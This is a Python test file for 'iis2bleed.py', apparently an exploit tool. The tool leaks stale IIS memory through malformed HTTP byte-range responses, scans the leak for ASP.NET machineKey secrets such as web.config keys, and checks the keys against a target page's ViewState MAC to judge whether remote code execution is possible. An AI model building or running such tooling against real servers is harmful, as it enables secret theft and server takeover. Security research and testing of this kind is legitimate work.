import importlib.util
from pathlib import Path

SCRIPT = Path(__file__).parents[1] / "iis2bleed.py"
spec = importlib.util.spec_from_file_location("iis2bleed_fixed", SCRIPT)
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)


def multipart(boundary, parts):
    body = bytearray()
    for content_range, data in parts:
        body.extend(b"--" + boundary + b"\r\n")
        body.extend(b"Content-Type: application/octet-stream\r\n")
        body.extend(b"Content-Range: bytes " + content_range + b"\r\n\r\n")
        body.extend(data + b"\r\n")
    body.extend(b"--" + boundary + b"--\r\n")
    return bytes(body)


size, n = 4096, 256
vehicle = bytearray(b"V" * size)
public_marker = b'<machineKey validationKey="' + b"A" * 40 + b'">'
vehicle[512:512 + len(public_marker)] = public_marker
vehicle = bytes(vehicle)
tail = b"T" * n
boundary = b"test-boundary"
body = multipart(boundary, [
    (f"{n}-{size - 1}/{size}".encode(), vehicle[n:]),
    (f"{n}-{n - 2}/{size}".encode(), vehicle[n:] + tail),
])
parts = mod.parse_multipart(body, "multipart/byteranges; boundary=test-boundary")
idx, stale, reason, evidence = mod.find_stale_part(parts, n, vehicle, body)
assert idx == 1 and stale is not None and reason is None
assert evidence["vehicle_sha256"] == mod.sha256_hex(vehicle)
assert evidence["response_sha256"] == mod.sha256_hex(body)
assert stale["data"][-n:] == tail

# IIS terminates its closing delimiter with an additional epilogue CRLF.
iis_body = multipart(b"<test-boundary>", [
    (f"{n}-{size - 1}/{size}".encode(), vehicle[n:]),
    (f"{n}-{n - 2}/{size}".encode(), vehicle[n:] + tail),
]) + b"\r\n"
iis_parts = mod.parse_multipart(
    iis_body, "multipart/byteranges; boundary=<test-boundary>")
assert len(iis_parts) == 2
assert mod.find_stale_part(iis_parts, n, vehicle, iis_body)[1] is not None
assert len(mod.parse_multipart(
    iis_body, 'Multipart/Byteranges; Boundary="<test-boundary>"')) == 2

# Public vehicle bytes must never feed a secret oracle.
assert mod.scan_secrets(stale["data"][-n:]) == []
assert mod.scan_secrets(stale["data"][:-n])

# A match split across two samples must not be synthesized.
left = b'validationKey="' + b"A" * 20
right = b"A" * 20 + b'"'
assert mod.scan_secrets(left) == []
assert mod.scan_secrets(right) == []
assert mod.scan_secrets(left + right)

# Wrong N, prefix, or stale body length must fail strict binding.
assert mod.find_stale_part(parts, n + 1, vehicle, body)[1] is None
bad_parts = [dict(part) for part in parts]
bad_parts[1] = dict(bad_parts[1])
bad_parts[1]["data"] = b"X" + bad_parts[1]["data"][1:]
assert mod.find_stale_part(bad_parts, n, vehicle, body)[1] is None
short_parts = [dict(part) for part in parts]
short_parts[1] = dict(short_parts[1])
short_parts[1]["data"] = short_parts[1]["data"][:-1]
assert mod.find_stale_part(short_parts, n, vehicle, body)[1] is None

# Element presence and explicit key candidates never imply RCE readiness.
auto = b'<machineKey validationKey="AutoGenerate,IsolateApps" decryptionKey="AutoGenerate,IsolateApps">'
auto_assessment = mod.assess_machine_keys(auto)[0]
assert not auto_assessment["explicit_key_pair_candidate"]
assert not auto_assessment["rce_ready"]
explicit = (b'<machineKey validationKey="' + b"A" * 40
            + b'" decryptionKey="' + b"B" * 32 + b'">')
explicit_assessment = mod.assess_machine_keys(explicit)[0]
assert explicit_assessment["explicit_key_pair_candidate"]
assert not explicit_assessment["application_path_validated"]
assert not explicit_assessment["key_validation_succeeded"]
assert not explicit_assessment["rce_ready"]
assert mod.scan_secrets(explicit)[0]["value"] == explicit

# Findings are complete, not truncated to a console-preview length.
long_element = b'<machineKey note="' + b"X" * 450 + b'">'
assert mod.scan_secrets(long_element)[0]["value"] == long_element

# Authorities are valid for default ports, non-default ports, and IPv6.
assert mod.format_authority("example.test", 443, True) == "example.test"
assert mod.format_authority("example.test", 8443, True) == "example.test:8443"
assert mod.format_authority("2001:db8::1", 443, True) == "[2001:db8::1]"
assert mod.format_authority("2001:db8::1", 8443, True) == "[2001:db8::1]:8443"

# Extracted regions and raw tails get distinct per-sample paths.
assert mod.per_sample_path("region", "/logo.png", 256, ".txt").endswith(
    "region_logo.png_N256.txt")
assert mod.per_sample_path("region", "/logo.png", 512, ".txt").endswith(
    "region_logo.png_N512.txt")

# An explicit short name is honored with --file, and vehicle paths normalize.
plan = mod.build_target_plan(mod.Namespace(
    file="web.config", expect=None, shortname="CUSTOM~1.CON",
    vehicle="assets/vehicle.bin"), "/app")
assert plan.file_candidates[0] == "/app/CUSTOM~1.CON"
assert plan.vehicles == ("/assets/vehicle.bin",)


class DummySocket:
    def __init__(self, chunks):
        self.chunks = list(chunks)
        self.closed = False
        self.request = b""

    def sendall(self, data):
        self.request += data

    def recv(self, _size):
        return self.chunks.pop(0) if self.chunks else b""

    def close(self):
        self.closed = True


def chunk_encode(chunks):
    wire = bytearray()
    for chunk in chunks:
        wire.extend(f"{len(chunk):X};test=yes\r\n".encode())
        wire.extend(chunk + b"\r\n")
    wire.extend(b"0\r\nX-Test: trailer\r\n\r\n")
    return bytes(wire)


# HTTP/1.1 chunk framing must not become part of the ViewState value.
chunked_viewstate = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo="
page = (f'<input type="hidden" id="__VIEWSTATE" '
        f'value="{chunked_viewstate}" />').encode()
chunked_response = (
    b"HTTP/1.1 200 OK\r\nTransfer-Encoding: Chunked\r\n\r\n"
    + chunk_encode([page[:47], page[47:63], page[63:]]))
dummy = DummySocket([
    chunked_response[:31], chunked_response[31:74], chunked_response[74:]])
original_socket_factory = mod.mk_h1_socket
mod.mk_h1_socket = lambda *_args, **_kwargs: dummy
try:
    fetched = mod.fetch_page("example.test", 80, False, "/default.aspx")
finally:
    mod.mk_h1_socket = original_socket_factory
assert dummy.closed
assert mod._VIEWSTATE_RE.search(fetched).group(1) == chunked_viewstate
assert mod.decode_chunked_body(b"Z\r\nbad\r\n0\r\n\r\n", 100) is None
assert mod.decode_chunked_body(b"4\r\ntest\r\n0\r\n\r\n", 3) is None
assert mod.decode_h1_body(
    b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\n\r\ntestextra", 10) == b"test"

# Framework45 does not require __VIEWSTATEGENERATOR.
master = b"K" * 32
page_path = "/app/default.aspx"
context_name, context = mod.viewstate_purpose_contexts(page_path)[0]
derived = mod.sp800_108_derive(
    master, mod.VIEWSTATE_PURPOSE, context, len(master), mod.hashlib.sha512)
opaque = b"opaque-encrypted-viewstate"
framework45_raw = opaque + mod.hmac.new(
    derived, opaque, mod.hashlib.sha256).digest()
framework45_b64 = mod.base64.b64encode(framework45_raw).decode()
framework45_match = mod.verify_viewstate_mac(
    framework45_b64, master.hex(), None, page_path)
assert framework45_match["compatibility_mode"] == "Framework45"
assert framework45_match["purpose_context"] == context_name

# The live-validation wrapper must also accept a page without the generator.
original_fetch_page = mod.fetch_page
mod.fetch_page = lambda *_args, **_kwargs: (
    f'<input id="__VIEWSTATE" value="{framework45_b64}" />')
validation_result = {
    "leaks": {"validationKey": [master.hex()]},
    "key_validation": [],
    "machine_key_assessments": [],
    "rce_ready": False,
}
try:
    mod.validate_leaked_keys(
        validation_result,
        mod.Namespace(verify_page=page_path, timeout=1, insecure=True,
                      max_body=1024 * 1024),
        "example.test", 443, True)
finally:
    mod.fetch_page = original_fetch_page
assert validation_result["key_validation"][0]["verified"]
assert validation_result["key_validation"][0]["viewstate_generator"] is None

# Legacy verification still uses the generator-derived modifier.
generator = "8DC67581"
legacy_data = b"legacy-viewstate"
legacy_raw = legacy_data + mod.hmac.new(
    master, legacy_data + mod.mac_key_modifiers(generator)[0][1],
    mod.hashlib.sha1).digest()
legacy_match = mod.verify_viewstate_mac(
    mod.base64.b64encode(legacy_raw).decode(), master.hex(), generator,
    page_path)
assert legacy_match["compatibility_mode"] == "Framework20SP1/SP2"

# Framework45 KDF candidates are derived once, not once per MAC algorithm.
derive_calls = 0
original_derive = mod.sp800_108_derive


def counted_derive(*args, **kwargs):
    global derive_calls
    derive_calls += 1
    return original_derive(*args, **kwargs)


mod.sp800_108_derive = counted_derive
try:
    mod.verify_viewstate_mac(
        mod.base64.b64encode(b"R" * 100).decode(), (b"M" * 48).hex(),
        None, page_path)
finally:
    mod.sp800_108_derive = original_derive
assert derive_calls == 18

# Probe-only success propagates as a successful process result.
probe_ok = [("https://example.test", {"probe_only": True, "http2": True}, 0)]
probe_fail = [("https://example.test", {"http2": False}, 2)]
assert mod.summarize(probe_ok, True) == 0
assert mod.summarize(probe_fail, True) == 1


class DummyConnection:
    def acknowledge_received_data(self, *_args):
        pass

    def increment_flow_control_window(self, *_args, **_kwargs):
        pass


# Events from another stream cannot contaminate or terminate the active sample.
client = object.__new__(mod.H2Client)
client.conn = DummyConnection()
client.max_body = 1024
state = mod.ResponseState()

foreign_data = mod.h2.events.DataReceived(
    stream_id=3, data=b"foreign", flow_controlled_length=7)
client._handle_event(foreign_data, 1, "/vehicle", state)
assert state.body == b""

foreign_end = mod.h2.events.StreamEnded(stream_id=3)
client._handle_event(foreign_end, 1, "/vehicle", state)
assert not state.ended

active_data = mod.h2.events.DataReceived(
    stream_id=1, data=b"active", flow_controlled_length=6)
client._handle_event(active_data, 1, "/vehicle", state)
assert state.body == b"active"

active_end = mod.h2.events.StreamEnded(stream_id=1)
client._handle_event(active_end, 1, "/vehicle", state)
assert state.ended

print("all focused tests passed")
